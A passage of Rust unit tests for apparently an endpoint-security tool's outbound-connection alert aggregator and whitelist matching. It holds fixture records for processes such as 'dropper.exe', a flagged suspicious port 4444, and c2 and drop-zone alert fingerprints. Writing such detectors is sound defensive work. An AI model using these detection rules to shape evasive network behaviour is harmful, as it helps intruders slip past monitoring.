                proc_name: "BackgroundDownload.exe".into(),
                exe_path: exe.clone(),
                remote: "[2001:4488:fc31::245b:ea21]:443".into(),
                is_susp_port: false,
            },
            OutboundCandidate {
                pid: 13236,
                proc_name: "BackgroundDownload.exe".into(),
                exe_path: exe.clone(),
                remote: "[2603:1061:14:160::1]:443".into(),
                is_susp_port: false,
            },
            OutboundCandidate {
                pid: 13236,
                proc_name: "BackgroundDownload.exe".into(),
                exe_path: exe,
                remote: "[2001:4488:f931::17de:1a3a]:443".into(),
                is_susp_port: false,
            },
        ];

        let alerts = aggregate_outbound_alerts(candidates, &HashSet::new());
        assert_eq!(alerts.len(), 1);
        assert!(
            alerts[0].title.contains("(6 "),
            "unexpected title: {}",
            alerts[0].title
        );
        assert!(
            alerts[0].detail.contains("13.85.16.224:443")
                && alerts[0].detail.contains("5")
                && alerts[0].detail.contains("PID 13236"),
            "unexpected detail: {}",
            alerts[0].detail
        );
        assert_eq!(alerts[0].remote_addr.as_deref(), Some("13.85.16.224:443"));

        // Single remote endpoint should omit "& N more/lainnya"
        let single = aggregate_outbound_alerts(
            vec![OutboundCandidate {
                pid: 4242,
                proc_name: "dropper.exe".into(),
                exe_path: None,
                remote: "185.199.108.153:443".into(),
                is_susp_port: false,
            }],
            &HashSet::new(),
        );
        assert_eq!(single.len(), 1);
        assert!(!single[0].detail.contains(" & "));

        // Same PID with both suspicious port and drop-zone produces 2 distinct alerts
        let split = aggregate_outbound_alerts(
            vec![
                OutboundCandidate {
                    pid: 7777,
                    proc_name: "dual.exe".into(),
                    exe_path: None,
                    remote: "1.2.3.4:4444".into(),
                    is_susp_port: true,
                },
                OutboundCandidate {
                    pid: 7777,
                    proc_name: "dual.exe".into(),
                    exe_path: None,
                    remote: "1.2.3.4:443".into(),
                    is_susp_port: false,
                },
            ],
            &HashSet::new(),
        );
        assert_eq!(split.len(), 2);
        assert!(split[0].fingerprint.contains(":port:"));
        assert!(split[1].fingerprint.contains(":dropzone:"));
    }

    #[test]
    fn whitelist_matches_fingerprint_process_name_and_exe_path() {
        let mut wl = HashSet::new();
        wl.insert("c2:13236:dropzone:tool.exe".to_string());
        wl.insert("backgrounddownload.exe".to_string());
        wl.insert(r"c:\temp\custom\helper.exe".to_string());

        assert!(is_whitelisted(&wl, "C2:13236:dropzone:tool.exe", None, None));
        assert!(is_whitelisted(
            &wl,
            "dropzone:99:other",
            Some("BackgroundDownload.EXE"),
            None
        ));
        assert!(is_whitelisted(
            &wl,
            "dropzone:100:helper.exe",
            Some("helper.exe"),
            Some(r"C:\Temp\Custom\Helper.exe")
        ));
        assert!(!is_whitelisted(
            &wl,
            "dropzone:101:unknown.exe",
            Some("unknown.exe"),
            Some(r"C:\Temp\unknown.exe")
        ));
    }
}
